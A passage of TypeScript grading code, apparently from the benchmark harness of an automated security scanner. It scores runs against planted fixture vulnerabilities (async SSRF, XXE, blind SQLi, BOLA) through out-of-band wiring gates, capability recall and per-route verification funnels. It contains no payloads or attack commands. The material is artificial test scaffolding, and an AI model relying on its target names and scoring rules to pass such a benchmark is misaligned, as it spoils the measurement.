     * Per Tier-A 4-hop slice funnel: dispatched → target route hit → verify called, plus the
     * oracle rejection histogram. Built from assignments/broker exchanges/replay specs only.
     */
    sliceFunnel: SliceFunnelRow[] | null
  } | null
  grade: {
    submitted: number
    truePositives: number
    falsePositives: number
    precision: number
    recall: number
    chains: ChainSummary[]
  } | null
  /** Wiring health, reported separately from capability criteria. */
  wiring: WiringReport
  criteria: GateCriterion[]
}

const ASYNC_TRUTH_IDS = ['wan-blind-sqli', 'wan-ssrf-async', 'wan-xxe-async'] as const
const MONO_4HOP_IDS = ['mono-billing-bola', 'mono-report-sqli', 'mono-admin-bfla'] as const

/**
 * Async-OOB truth targets. They are the *only* members of the OOB wiring denominator: a
 * capability miss on blind SQLi or an incomplete exfil chain says nothing about whether the
 * async callback wiring worked, so those stay in the capability gate.
 */
const ASYNC_OOB_TRUTH: ReadonlyArray<{ id: string; kind: 'ssrf' | 'xxe'; label: string }> = [
  { id: 'wan-ssrf-async', kind: 'ssrf', label: 'Async SSRF' },
  { id: 'wan-xxe-async', kind: 'xxe', label: 'Async XXE' },
]

/** Planted Realism #2 capability targets (one chain member is the exfil chain itself). */
const WAN_CAPABILITY_TARGETS: ReadonlyArray<{ id: string; label: string }> = [
  { id: 'wan-ssrf-async', label: 'Async SSRF' },
  { id: 'wan-xxe-async', label: 'Async XXE' },
  { id: 'wan-blind-sqli', label: 'Blind SQLi (callback oracle)' },
  { id: 'wan-oob-exfil', label: 'wan-oob-exfil chain complete' },
]

export interface AsyncCanaryCount {
  /** Canary rows minted for this async OOB kind. */
  minted: number
  /** Canaries whose callback actually fired (`triggered` or `hit_count > 0`). */
  fired: number
}

export interface AsyncCanaryEvidence {
  ssrf: AsyncCanaryCount
  xxe: AsyncCanaryCount
}

export type OobWiringBasis = 'fired_canaries' | 'all_minted_canaries' | 'none'

/** Async-OOB wiring reliability, deliberately disjoint from fixture capability recall. */
export interface OobWiringGate {
  /** missed / denominator; `null` when no async canary evidence exists. */
  rate: number | null
  missed: number
  denominator: number
  basis: OobWiringBasis
  firedTargets: string[]
  mintedTargets: string[]
  missedTargets: string[]
}

/** Fixture capability recall over every planted #2 target. */
export interface OobCapabilityGate {
  confirmed: number
  planted: number
  recall: number | null
  members: Array<{ id: string; label: string; confirmed: boolean }>
}

export interface OobGateResult {
  wiring: OobWiringGate
  capability: OobCapabilityGate
}

export interface OobGateInput {
  /** Structured canary rows; `null` means the table could not be read. */
  canaries: AsyncCanaryEvidence | null
  confirmed: {
    asyncSsrf: boolean
    asyncXxe: boolean
    blindSqli: boolean
    chainComplete: boolean
  }
  /** Fixture collector callbacks (supplementary fired evidence). */
  fixtureCallbacks?: Record<string, boolean>
  /** Durable `pending_oob` subscriptions; only used when canary rows are unreadable. */
  pendingOobRegistered?: number | null
}

/**
 * Split Realism #2 into two orthogonal gates.
 *
 * Wiring FNR answers "when an async-OOB canary fired, did the product convert it?". Its
 * denominator is fired canary *targets* (SSRF/XXE), falling back to all minted async targets when
 * nothing fired, and `null` when nothing was minted. Blind SQLi and the exfil chain are capability
 * targets only — mixing them into this denominator is exactly the measurement dishonesty this gate
 * removes.
 *
 * Capability recall answers "how many of the planted #2 targets did the product confirm?", over
 * async SSRF, async XXE, blind SQLi and the completed exfil chain.
 */
export function computeOobGates(input: OobGateInput): OobGateResult {
  const capabilityMembers = WAN_CAPABILITY_TARGETS.map(target => ({
    id: target.id,
    label: target.label,
    confirmed: target.id === 'wan-oob-exfil'
      ? input.confirmed.chainComplete
      : target.id === 'wan-blind-sqli'
        ? input.confirmed.blindSqli
        : target.id === 'wan-ssrf-async'
          ? input.confirmed.asyncSsrf
          : input.confirmed.asyncXxe,
  }))
  const capabilityConfirmed = capabilityMembers.filter(member => member.confirmed).length
  const capability: OobCapabilityGate = {
    confirmed: capabilityConfirmed,
    planted: capabilityMembers.length,
    recall: capabilityMembers.length === 0 ? null : capabilityConfirmed / capabilityMembers.length,
    members: capabilityMembers,
  }

  const pendingFallback = input.canaries === null && (input.pendingOobRegistered ?? 0) > 0
  const targets = ASYNC_OOB_TRUTH.map(target => {
    const counts = input.canaries?.[target.kind] ?? { minted: 0, fired: 0 }
    const confirmed = target.kind === 'ssrf' ? input.confirmed.asyncSsrf : input.confirmed.asyncXxe
    // A confirmed async finding is itself proof that the callback fired, even when the canary row
    // was pruned before the harness read it.
    const fired = counts.fired > 0 || Boolean(input.fixtureCallbacks?.[target.kind]) || confirmed
    const minted = counts.minted > 0 || fired || pendingFallback
    return { id: target.id, minted, fired, confirmed }
  })

  const firedTargets = targets.filter(target => target.fired).map(target => target.id)
  const mintedTargets = targets.filter(target => target.minted).map(target => target.id)
  let basis: OobWiringBasis = 'none'
  let population: typeof targets = []
  if (firedTargets.length > 0) {
    basis = 'fired_canaries'
    population = targets.filter(target => target.fired)
  } else if (mintedTargets.length > 0) {
    basis = 'all_minted_canaries'
    population = targets.filter(target => target.minted)
  }
  const missedTargets = population.filter(target => !target.confirmed).map(target => target.id)
  const wiring: OobWiringGate = {
    rate: population.length === 0 ? null : missedTargets.length / population.length,
    missed: missedTargets.length,
    denominator: population.length,
    basis,
    firedTargets,
    mintedTargets,
    missedTargets,
  }
  return { wiring, capability }
}

/** Read the structured canary rows for the async-OOB kinds. `null` when unreadable. */
export function readAsyncCanaryEvidence(storage: Store, runId: string): AsyncCanaryEvidence | null {
  try {
    const rows = storage.client.prepare(
      'select purpose, triggered, hit_count from canaries where run_id = ?',
    ).all(runId) as Array<{ purpose?: unknown; triggered?: unknown; hit_count?: unknown }>
    const evidence: AsyncCanaryEvidence = { ssrf: { minted: 0, fired: 0 }, xxe: { minted: 0, fired: 0 } }
    for (const row of rows) {
      const purpose = typeof row.purpose === 'string' ? row.purpose.toLowerCase() : ''
      const kind = purpose.includes('ssrf') ? 'ssrf' : purpose.includes('xxe') ? 'xxe' : null
      if (!kind) continue
      evidence[kind].minted += 1
      const triggered = row.triggered === true || Number(row.triggered) === 1
      if (triggered || Number(row.hit_count) > 0) evidence[kind].fired += 1
    }
    return evidence
  } catch {
    return null
  }
}

// ---------------------------------------------------------------------------------------------
// Realism #4 per-slice funnel (Tier-A 4-hop)
// ---------------------------------------------------------------------------------------------

export interface SliceFunnelRoute {
  id: string
  method: string
  route: string
}

export interface SliceFunnelArtifacts {
  /** Worker assignments with the labels the brief carried and the fact-linked routes. */
  dispatches: Array<{
    assignmentId: string
    labels: string[]
    factRoutes: Array<{ method: string; route: string }>
  }>
  /** Broker exchanges: the exact method + concrete path each assignment put on the wire. */
  hits: Array<{ assignmentId: string; method: string; route: string }>
  /** Replay verification calls, with the structural rejection code when the oracle said no. */
  verifications: Array<{
    /** Replay-spec identity; repeated requests inside one spec count as one verification call. */
    specId?: number
    method: string
    route: string
    verdict: string | null
    rejectionCode: string | null
    attempts: number
  }>
}

export interface SliceFunnelRow {
  id: string
  method: string
  route: string
  dispatched: number
  targetRouteHit: number
  verifyCalled: number
  oracleRejectedBy: Record<string, number>
  confirmed: boolean
  attribution: 'fact_link' | 'brief_target' | 'route_hit' | 'none'
}

/** Path prefix before the first template parameter, used to attribute brief text to a slice. */
function routeStem(route: string): string {
  const stem = (route.split(/[:{<]/)[0] ?? route).replace(/\/+$/, '')
  return stem.length >= 5 ? stem : ''
}

function sliceRouteMatches(method: string, pattern: string, candidateMethod: string, candidate: string): boolean {
  const left = method.toUpperCase()
  const right = candidateMethod.toUpperCase()
  if (left !== 'ANY' && right !== 'ANY' && left !== right) return false
  return endpointMatches(pattern, candidate) || endpointMatches(candidate, pattern)
}

/**
 * Compute the per-slice dispatch → route-hit → verify funnel. Pure: every input is a structured
 * artifact row, so a truncated brief (dispatched>0, route hit 0), a dead verification call
 * (route hit>0, verify called 0) and an oracle rejection (histogram) are distinguishable.
 */
export function computeSliceFunnels(input: {
  slices: SliceFunnelRoute[]
  artifacts: SliceFunnelArtifacts
  confirmedIds: ReadonlySet<string>
}): SliceFunnelRow[] {
  return input.slices.map(slice => {
    const factLinked = input.artifacts.dispatches.filter(dispatch =>
      dispatch.factRoutes.some(fact => sliceRouteMatches(slice.method, slice.route, fact.method, fact.route)))
    const briefTargeted = input.artifacts.dispatches.filter(dispatch => {
      const stem = routeStem(slice.route)
      return stem.length > 0 && dispatch.labels.some(label => label.includes(stem))
    })
    const hitAssignments = new Set(input.artifacts.hits
      .filter(hit => sliceRouteMatches(slice.method, slice.route, hit.method, hit.route))
      .map(hit => hit.assignmentId))
    const dispatched = new Set([
      ...factLinked.map(dispatch => dispatch.assignmentId),
      ...briefTargeted.map(dispatch => dispatch.assignmentId),
      ...hitAssignments,
    ])
    const verificationRows = input.artifacts.verifications
      .filter(row => sliceRouteMatches(slice.method, slice.route, row.method, row.route))
    // One verification call per replay spec, even when several of its steps hit the route.
    const seenSpecs = new Set<string>()
    const verificationCalls = verificationRows.filter(row => {
      const key = row.specId !== undefined
        ? `spec:${row.specId}`
        : `${row.method} ${row.route} ${row.verdict ?? ''} ${row.rejectionCode ?? ''}`
      if (seenSpecs.has(key)) return false
      seenSpecs.add(key)
      return true
    })
    const oracleRejectedBy: Record<string, number> = {}
    for (const row of verificationCalls) {
      if (!row.rejectionCode) continue
      oracleRejectedBy[row.rejectionCode] = (oracleRejectedBy[row.rejectionCode] ?? 0) + 1
    }
    const attribution: SliceFunnelRow['attribution'] = factLinked.length
      ? 'fact_link'
      : briefTargeted.length
        ? 'brief_target'
        : hitAssignments.size
          ? 'route_hit'
          : 'none'
    return {
      id: slice.id,
      method: slice.method,
      route: slice.route,
      dispatched: dispatched.size,
      targetRouteHit: hitAssignments.size,
      verifyCalled: verificationCalls.length,
      oracleRejectedBy,
      confirmed: input.confirmedIds.has(slice.id),
      attribution,
    }
  })
}

/** Structural rejection code for a replay verdict. Never reads free-form prose. */
export function verificationRejectionCode(feedback: Record<string, unknown> | null): {
  verdict: string | null
  code: string | null
} {
  if (!feedback) return { verdict: null, code: null }
  const verdict = typeof feedback.verdict === 'string' ? feedback.verdict : null
  if (verdict === 'confirmed' || verdict === 'static_verified') return { verdict, code: null }
  if (typeof feedback.jqError === 'string' && feedback.jqError.length > 0) return { verdict, code: 'jq_error' }
  if (feedback.spaCatchallMatched === true) return { verdict, code: 'spa_catchall' }
  if (typeof feedback.failedStepId === 'string' && feedback.failedStepId.length > 0) return { verdict, code: 'step_failed' }
  if (verdict === 'dismissed') return { verdict, code: 'dismissed' }
  if (verdict === 'inconclusive') return { verdict, code: 'inconclusive' }
  return { verdict, code: 'unclassified' }
}

/** Collect every `{method, pathAndQuery}` request embedded in a DeclarativeReplaySpec. */
function collectSpecRequests(node: unknown, out: Array<{ method: string; route: string }>, depth = 0): void {
  if (depth > 8 || node === null || typeof node !== 'object') return
  if (Array.isArray(node)) {
    for (const item of node) collectSpecRequests(item, out, depth + 1)
    return
  }
  const obj = node as Record<string, unknown>
  if (typeof obj.method === 'string' && typeof obj.pathAndQuery === 'string') {
    out.push({ method: obj.method.toUpperCase(), route: canonicalRoutePath(obj.pathAndQuery) })
  }
  for (const value of Object.values(obj)) collectSpecRequests(value, out, depth + 1)
}

/** Read the structured rows the #4 funnel needs. Missing tables degrade to empty evidence. */
export function readSliceFunnelArtifacts(storage: Store, runId: string): SliceFunnelArtifacts {
  const dispatches: SliceFunnelArtifacts['dispatches'] = []
  const hits: SliceFunnelArtifacts['hits'] = []
  const verifications: SliceFunnelArtifacts['verifications'] = []
  try {
    const factRoutes = new Map<string, Array<{ method: string; route: string }>>()
    const factRows = storage.client.prepare('select id, data from facts where run_id = ?').all(runId) as Array<{
      id?: unknown
      data?: unknown
    }>
    for (const row of factRows) {
      const data = parseJsonObject(row.data)
      if (!data || data.source !== 'program_graph' || typeof data.endpoint !== 'string') continue
      const method = typeof data.method === 'string' ? data.method.toUpperCase() : 'GET'
      const id = typeof row.id === 'string' ? row.id : ''
      if (!id) continue
      const list = factRoutes.get(id) ?? []
      list.push({ method, route: canonicalRoutePath(data.endpoint) })
      factRoutes.set(id, list)
    }
    const assignmentRows = storage.client.prepare(
      'select id, title, objective, parent_fact_ids from assignments where run_id = ?',
    ).all(runId) as Array<{ id?: unknown; title?: unknown; objective?: unknown; parent_fact_ids?: unknown }>
    for (const row of assignmentRows) {
      const assignmentId = typeof row.id === 'string' ? row.id : ''
      if (!assignmentId) continue
      const parentIds = Array.isArray(row.parent_fact_ids)
        ? row.parent_fact_ids.filter((value): value is string => typeof value === 'string')
        : []
      dispatches.push({
        assignmentId,
        labels: [row.title, row.objective].filter((value): value is string => typeof value === 'string' && value.length > 0),
        factRoutes: parentIds.flatMap(id => factRoutes.get(id) ?? []),
      })
    }
    const exchangeRows = storage.client.prepare(
      'select assignment_id, method, path_and_query from broker_exchanges where run_id = ?',
    ).all(runId) as Array<{ assignment_id?: unknown; method?: unknown; path_and_query?: unknown }>
    for (const row of exchangeRows) {
      if (typeof row.assignment_id !== 'string' || typeof row.method !== 'string' || typeof row.path_and_query !== 'string') continue
      hits.push({
        assignmentId: row.assignment_id,
        method: row.method.toUpperCase(),
        route: canonicalRoutePath(row.path_and_query),
      })
    }
    const specRows = storage.client.prepare(
      'select spec, last_verification_diff, attempt_count from replay_specs where run_id = ?',
    ).all(runId) as Array<{ spec?: unknown; last_verification_diff?: unknown; attempt_count?: unknown }>
    for (const [specIndex, row] of specRows.entries()) {
      let requests: Array<{ method: string; route: string }> = []
      try {
        collectSpecRequests(typeof row.spec === 'string' ? JSON.parse(row.spec) : row.spec, requests)
      } catch {
        requests = []
      }
      if (requests.length === 0) continue
      const feedback = parseJsonObject(row.last_verification_diff)
      const { verdict, code } = verificationRejectionCode(feedback)
      const attempts = Number(row.attempt_count)
      for (const request of requests) {
        verifications.push({
          specId: specIndex,
          method: request.method,
          route: request.route,
          verdict,
          rejectionCode: code,
          attempts: Number.isFinite(attempts) ? attempts : 0,
        })
      }
    }
  } catch {
    // A missing table means "no evidence", never a synthetic zero funnel.
  }
  return { dispatches, hits, verifications }
}

function truePositiveIds(grade: GradeResult | null): Set<string> {
  const ids = new Set<string>()
  if (!grade) return ids
  for (const claim of grade.claims) {
    if (claim.kind === 'true_positive' && claim.matched) ids.add(claim.matched.id)
  }
  return ids
}

function routeCandidatePaths(path: string): string[] {
  const candidates = [path]
  if (path.startsWith('/idp/')) candidates.push(path.slice('/idp'.length))
  if (path.startsWith('/assets/')) candidates.push(path.slice('/assets'.length))
  return candidates
}

function routeDiscovered(route: RouteRef, endpoints: EndpointRow[]): boolean {
  const method = route.method?.toUpperCase()
  return endpoints.some(endpoint => {
    if (method && method !== 'ANY' && endpoint.method.toUpperCase() !== method) return false
    return routeCandidatePaths(route.path).some(path =>
      endpointMatches(path, endpoint.pathTemplate) || endpointMatches(endpoint.pathTemplate, path),
    )
  })
}

export function computeRouteDiscovery(routes: RouteRef[], endpoints: EndpointRow[]): RouteDiscovery {
  // Framework internals are not product routes: liveness probes, CORS preflight, catch-all
  // handlers and fixture-only test hooks would otherwise depress (or inflate) discovery.
  const declared = routes.filter(route => isGateRoute(route))
  let discovered = 0
  const missing: string[] = []
  for (const route of declared) {
    if (routeDiscovered(route, endpoints)) discovered += 1
    else missing.push(`${route.method} ${route.path}`)
  }
  return {
    discovered,
    total: declared.length,
    pct: declared.length === 0 ? 1 : discovered / declared.length,
    missing: missing.slice(0, 50),
  }
}

function isGateRoute(route: RouteRef): boolean {
  const path = route.path
  const method = route.method?.toUpperCase() ?? 'GET'
  if (!path || !path.startsWith('/') || path === '*') return false
  if (method === 'OPTIONS' || method === 'ANY') return false
  if (path.startsWith('/__realism__') || path.startsWith('/__collector__') || path.startsWith('/__staging__')) return false
  if (/\/health\/?$/.test(path)) return false
  // Passive CDN chunks and external-IdP metadata are deliberately never actively probed by the
  // product (asset origins are hydration-only; the IdP is an auth dependency). Counting them in a
  // route-discovery gate would penalise the safety contract rather than measure target coverage.
  if (path.startsWith('/assets/') || path.startsWith('/idp/')) return false
  return true
}

function stagingOrphans(fixture: StartedFixture): string[] {
  const extras = fixture as unknown as { orphans?: (runId?: string) => string[] }
  try { return extras.orphans?.() ?? [] } catch { return [] }
}

function wanCallbacks(fixture: StartedFixture): Record<string, boolean> {
  const extras = fixture as unknown as {
    collector?: { events: () => Array<{ kind: string }> }
  }
  try {
    const events = extras.collector?.events() ?? []
    const kinds = new Set(events.map(event => event.kind))
    return Object.fromEntries(['sqli', 'ssrf', 'xxe', 'webhook'].map(kind => [kind, kinds.has(kind)]))
  } catch {
    return {}
  }
}

function persistedEndpointCount(storage: Store, runId: string): number | null {
  return countSql(storage, 'select count(*) as c from endpoints where run_id = ?', runId)
}

interface RunEventRow {
  kind: string
  detail: Record<string, unknown> | null
}

function parseJsonObject(raw: unknown): Record<string, unknown> | null {
  if (raw && typeof raw === 'object' && !Array.isArray(raw)) return raw as Record<string, unknown>
  if (typeof raw !== 'string' || raw.length === 0) return null
  try {
    const parsed = JSON.parse(raw) as unknown
    return parsed && typeof parsed === 'object' && !Array.isArray(parsed) ? parsed as Record<string, unknown> : null
  } catch {
    return null
  }
}

function readRunEvents(storage: Store, runId: string): RunEventRow[] | null {
  try {
    const rows = storage.client.prepare(
      'select kind, detail from events where run_id = ? order by id asc',
    ).all(runId) as Array<{ kind?: unknown; detail?: unknown }>
    return rows.flatMap(row => typeof row.kind === 'string'
      ? [{ kind: row.kind, detail: parseJsonObject(row.detail) }]
      : [])
  } catch {
    return null
  }
}

/** Count query that is explicit about failure: `null` means unmeasured, never a synthetic zero. */
function countSql(storage: Store, sql: string, ...params: Array<string | number>): number | null {
  try {
    const row = storage.client.prepare(sql).get(...params) as { c?: unknown } | undefined
    if (!row || row.c === undefined || row.c === null) return null
    const value = Number(row.c)
    return Number.isFinite(value) ? value : null
  } catch {
    return null
  }
}

/** Nearest-rank percentile over real observations; `null` when there are too few samples. */
export function percentile(values: readonly number[], p: number, minimumSamples = 20): number | null {
  const clean = values.filter(value => Number.isFinite(value) && value >= 0).sort((a, b) => a - b)
  if (clean.length < minimumSamples) return null
  const index = Math.min(clean.length - 1, Math.max(0, Math.ceil(p * clean.length) - 1))
  return clean[index] ?? null
}

interface OobRunMetrics {
  registered: number
  promoted: number
  latePromoted: number
}

/**
 * Count OOB subscriptions the engine actually converted through `ProofReceipt`.
 *
 * The bounded drain counter (`oob.drain_complete.promotedLate`) only sees relay promotions queued
 * after the drain started. A late callback that landed while the last verification worker was
 * finishing is converted by the pre-drain `promoteReceiptOob` pass instead, so the drain counter
 * stays at zero even though findings were created. `oob.receipt_confirmed` is emitted once per
 * converted subscription and is the authoritative "promoted into a finding" count.
 *
 * Distinct subscriptions are counted once even if a retry emitted a second confirmation. An event
 * without a subscription id still counts once (the conversion happened).
 */
export function countReceiptPromotions(events: RunEventRow[] | null): number | null {
  if (events === null) return null
  const subscriptions = new Set<string>()
  let unidentified = 0
  for (const event of events) {
    if (event.kind !== 'oob.receipt_confirmed') continue
    const id = event.detail?.oobSubscriptionId
    if (typeof id === 'string' && id.length > 0) subscriptions.add(id)
    else unidentified += 1
  }
  return subscriptions.size + unidentified
}

/**
 * Resolve the reported `latePromotions` from conversion evidence, falling back to the drain
 * counter for runs where the receipt event path was not recorded.
 *
 * Conversion events win because they match the finding count the gate is about; the drain counter
 * remains a legacy/fallback measurement when no conversion evidence is available.
 */
export function resolveLatePromotions(input: {
  /** `promotedLate` meta from the latest `oob.drain_complete` event. */
  drainPromotedLate: number | null
  /** `promotedReceipts` meta from the same drain event (conversions attributed by the drain). */
  drainPromotedReceipts: number | null
  /** Distinct `oob.receipt_confirmed` subscriptions (null when the event log is unreadable). */
  receiptConfirmed: number | null
  /** Late promotions observed directly in the durable `pending_oob` relay rows. */
  pendingLatePromoted: number | null
}): number | null {
  const converted = Math.max(input.receiptConfirmed ?? 0, input.drainPromotedReceipts ?? 0)
  if (converted > 0) return converted
  if (input.drainPromotedLate !== null) return input.drainPromotedLate
  // A run can be finalized before the bounded drain records its event (wall cap / interruption).
  // The relay rows still prove the promotion, so report it rather than a drain-only zero.
  if (input.pendingLatePromoted !== null) return input.pendingLatePromoted
  if (input.receiptConfirmed !== null) return 0
  return null
}

function numberOrNull(value: unknown): number | null {
  return typeof value === 'number' && Number.isFinite(value) ? value : null
}

/** Read the per-run OOB relay rows. The relay lives beside the run store in the cell data dir. */
function readOobRunMetrics(dataDir: string, runId: string): OobRunMetrics | null {
  const path = join(dataDir, 'oob-relay.sqlite')
  if (!existsSync(path)) return null
  let db: DatabaseSync | null = null
  try {
    db = new DatabaseSync(path, { readOnly: true })
    const rows = db.prepare(
      'select status, created_at, immediate_ms, promoted_at from pending_oob where run_id = ?',
    ).all(runId) as Array<{ status?: unknown; created_at?: unknown; immediate_ms?: unknown; promoted_at?: unknown }>
    let registered = 0
    let promoted = 0
    let latePromoted = 0
    for (const row of rows) {
      registered += 1
      if (row.status !== 'promoted') continue
      promoted += 1
      const createdAt = Number(row.created_at)
      const promotedAt = Number(row.promoted_at)
      const immediateMs = Number(row.immediate_ms)
      if (Number.isFinite(createdAt) && Number.isFinite(promotedAt) && Number.isFinite(immediateMs)
        && promotedAt - createdAt > immediateMs) {
        latePromoted += 1
      }
    }
    return { registered, promoted, latePromoted }
  } catch {
    return null
  } finally {
    try { db?.close() } catch { /* best-effort */ }
  }
}

function normalizeRouteTemplate(path: string): string {
  return path.split('?')[0]!.replace(/\{([^}]+)\}/g, ':$1')
}

interface CodeLeadRow {
  method: string
  endpoint: string
}

function readProgramGraphLeads(storage: Store, runId: string): CodeLeadRow[] | null {
  try {
    const rows = storage.client.prepare(
      "select data from facts where run_id = ? and kind = 'note'",
    ).all(runId) as Array<{ data?: unknown }>
    const leads: CodeLeadRow[] = []
    for (const row of rows) {
      const data = parseJsonObject(row.data)
      if (!data || data.source !== 'program_graph') continue
      const method = typeof data.method === 'string' ? data.method.toUpperCase() : ''
      const endpoint = typeof data.endpoint === 'string' ? data.endpoint : ''
      if (method && endpoint.startsWith('/')) leads.push({ method, endpoint })
    }
    return leads
  } catch {
    return null
  }
}

/** Page the full endpoint store without the store's default 500-row page limit. */
export function listAllEndpoints(storage: Store, runId: string): EndpointRow[] {
  const out: EndpointRow[] = []
  const pageSize = 500
  for (let offset = 0; offset < 100_000; offset += pageSize) {
    const page = storage.listEndpoints(runId, { limit: pageSize, offset })
    out.push(...page)
    if (page.length < pageSize) break
  }
  return out
}

/** One identity for `:id`, `<int:id>` and `{id}` spellings of the same path template. */
export function canonicalRoutePath(path: string): string {
  return path
    .split('?')[0]!
    .replace(/[<{](?:int:|str:|uuid:|slug:|path:)?([A-Za-z_][A-Za-z0-9_]*)[>}]/g, ':$1')
    .replace(/\/+$/, '') || '/'
}

function routeIdentity(method: string, path: string): string {
  return `${method.toUpperCase()} ${canonicalRoutePath(path)}`
}

interface CodeLeadStats {
  total: number
  fourHop: number
  endpoints: string[]
}

/** Program-Graph leads persisted as facts (deterministic --no-llm path). */
function codeLeadStats(storage: Store, runId: string): CodeLeadStats {
  const seen = new Set<string>()
  const endpoints: string[] = []
  let fourHop = 0
  try {
    const rows = storage.client
      .prepare('select data from facts where run_id = ?')
      .all(runId) as Array<{ data?: string }>
    for (const row of rows) {
      if (!row.data) continue
      let data: Record<string, unknown>
      try { data = JSON.parse(row.data) as Record<string, unknown> } catch { continue }
      if (data.source !== 'program_graph' || data.kind !== 'det_lead') continue
      const reason = typeof data.reason === 'string' ? data.reason : ''
      const hops = Number(/\((\d+) hops?\)/.exec(reason)?.[1] ?? 0)
      const method = typeof data.method === 'string' ? data.method : 'GET'
      const endpoint = typeof data.endpoint === 'string' ? data.endpoint : ''
      if (!endpoint) continue
      const key = `${method.toUpperCase()} ${endpoint} ${String(data.file ?? '')}:${String(data.line ?? '')}`
      if (seen.has(key)) continue
      seen.add(key)
      if (hops >= 4) {
        fourHop += 1
        endpoints.push(`${method.toUpperCase()} ${endpoint}`)
      }
    }
  } catch { /* facts table unavailable */ }
  return { total: seen.size, fourHop, endpoints }
}

interface ProbePlanStats {
  totalRoutes: number
  priority: number
  schemaTyped: number
  probeSubset: number
  clusters: number
}

function probePlanStats(storage: Store, runId: string): ProbePlanStats | null {
  try {
    const row = storage.client
      .prepare("select detail from events where run_id = ? and kind = 'phase0.probe_plan' order by rowid desc limit 1")
      .get(runId) as { detail?: string } | undefined
    if (!row?.detail) return null
    const detail = JSON.parse(row.detail) as Partial<ProbePlanStats>
    if (typeof detail.totalRoutes !== 'number') return null
    return {
      totalRoutes: detail.totalRoutes,
      priority: Number(detail.priority ?? 0),
      schemaTyped: Number(detail.schemaTyped ?? 0),
      probeSubset: Number(detail.probeSubset ?? 0),
      clusters: Number(detail.clusters ?? 0),
    }
  } catch {
    return null
  }
}

/**
 * Count truth 4-hop sinks that Phase-0 ranked into Tier A.
 *
 * Tier A is the hypothesis-linked priority set (`rankAndClusterAstRoutes`). The harness observes it
 * through the Program-Graph code→runtime lead facts Phase-0 persists for exactly those routes.
 * `null` means Phase-0 produced no ranking evidence at all; zero means ranking ran but missed.
 */
function tierA4HopSinkCount(input: {
  fixture: string
  events: RunEventRow[] | null
  leads: CodeLeadRow[] | null
}): number | null {
  if (input.fixture !== 'monorepo-whitebox') return null
  if (input.events === null && input.leads === null) return null
  const ranked = (input.events ?? []).some(event =>
    event.kind === 'phase0.probe_plan' || event.kind === 'phase0.code_leads')
  if (!ranked) return null
  const leads = input.leads ?? []
  if (!leads.length) return 0
  const truth = loadTruth('monorepo-whitebox')
  let matched = 0
  for (const id of MONO_4HOP_IDS) {
    const finding = truth.findings.find(entry => entry.id === id)
    if (!finding) continue
    const want = normalizeRouteTemplate(finding.endpoint)
    const hit = leads.some(lead =>
      (!finding.method || lead.method === finding.method.toUpperCase())
      && endpointMatches(want, normalizeRouteTemplate(lead.endpoint)))
    if (hit) matched += 1
  }
  return matched
}

/** Per Tier-A 4-hop slice funnel for Realism #4. */
function monorepoSliceFunnel(storage: Store, runId: string, confirmed: ReadonlySet<string>): SliceFunnelRow[] {
  const truth = loadTruth('monorepo-whitebox')
  const slices: SliceFunnelRoute[] = MONO_4HOP_IDS.flatMap(id => {
    const finding = truth.findings.find(entry => entry.id === id)
    if (!finding) return []
    return [{
      id,
      method: (finding.method ?? 'GET').toUpperCase(),
      route: normalizeRouteTemplate(finding.endpoint),
    }]
  })
  return computeSliceFunnels({
    slices,
    artifacts: readSliceFunnelArtifacts(storage, runId),
    confirmedIds: confirmed,
  })
}

function siblingSuppressionObserved(fixture: string, events: RunEventRow[] | null): boolean | null {
  if (fixture !== 'monorepo-whitebox') return null
  if (events === null) return null
  if (events.some(event => event.kind === 'phase0.siblings_suppressed')) return true
  const phase0Ran = events.some(event =>
    event.kind === 'phase0.probe_plan'
    || event.kind === 'phase0.declared_surface'
    || event.kind === 'phase0.discovery'
    || event.kind === 'code_audit.started')
  return phase0Ran ? false : null
}

/** Collect the wiring observations for one cell. Missing data is reported as `null`. */
export function collectWiringMetrics(input: {
  fixture: string
  storage: Store
  runId: string
  dataDir: string
  routes: RouteRef[]
  broker?: BrokerObservation
  storeWriteSamples?: readonly number[]
  /** Precomputed split OOB gates (computed from grade + canary rows by the caller). */
  oobGates?: OobGateResult | null
}): WiringMetricValues {
  const events = readRunEvents(input.storage, input.runId)
  const drainEvent = events?.filter(event => event.kind === 'oob.drain_complete').at(-1)
  const oobDrainWaitedMs = typeof drainEvent?.detail?.oobDrainMs === 'number'
    ? Number(drainEvent.detail.oobDrainMs)
    : null
  const drainPromotedLate = numberOrNull(drainEvent?.detail?.promotedLate)
  const drainPromotedReceipts = numberOrNull(drainEvent?.detail?.promotedReceipts)
  const receiptConfirmed = countReceiptPromotions(events)

  const oob = readOobRunMetrics(input.dataDir, input.runId)
  // Conversion events are authoritative; the drain counter alone misses receipts converted before
  // the bounded drain started (see countReceiptPromotions).
  const latePromotions = resolveLatePromotions({
    drainPromotedLate,
    drainPromotedReceipts,
    receiptConfirmed,
    pendingLatePromoted: oob?.latePromoted ?? null,
  })
  const leads = readProgramGraphLeads(input.storage, input.runId)

  const approvalRequestsCreated = countSql(
    input.storage, 'select count(*) as c from approval_requests where run_id = ?', input.runId,
  )
  const approvalBlocks = countSql(
    input.storage,
    `select count(*) as c from approval_requests
      where run_id = ? and (status = 'pending' or decided_by is null or decided_by not like 'auto-review:%')`,
    input.runId,
  )
  const parkedWorkers = countSql(
    input.storage,
    'select count(*) as c from assignments where run_id = ? and approval_parked_at is not null',
    input.runId,
  )

  const broker = input.broker
  const staging = input.fixture === 'staging-concurrency'
  return {
    pendingOobRegistered: oob?.registered ?? null,
    oobDrainWaitedMs,
    lateCallbacksMatched: oob?.latePromoted ?? null,
    latePromotions,
    approvalBlocks,
    approvalRequestsCreated,
    brokerDeniedMutations: broker?.deniedMutations ?? null,
    brokerDeniedTotal: broker?.deniedTotal ?? null,
    brokerDeniedReasons: broker?.deniedReasons ?? null,
    parkedWorkers,
    h2SinglePacketBursts: staging ? (broker?.h2SinglePacketBursts ?? null) : null,
    http1FallbackBursts: staging ? (broker?.http1FallbackBursts ?? null) : null,
    raceBursts: staging ? (broker?.raceBursts ?? null) : null,
    storedEndpoints: persistedEndpointCount(input.storage, input.runId),
    declaredEndpoints: input.routes.length,
    storeWriteP99Ms: percentile(input.storeWriteSamples ?? [], 0.99),
    siblingDerivationSuppressed: siblingSuppressionObserved(input.fixture, events),
    tierA4HopSinks: tierA4HopSinkCount({ fixture: input.fixture, events, leads }),
    leakedEntities: null,
    oobWiringFnr: input.fixture === 'wan-oob' ? (input.oobGates?.wiring ?? null) : null,
  }
}

function numericWiringCriterion(input: {
  id: string
  label: string
  value: number | null
  ok: (value: number) => boolean
  observed: string
}): WiringCriterion {
  if (input.value === null || !Number.isFinite(input.value)) {
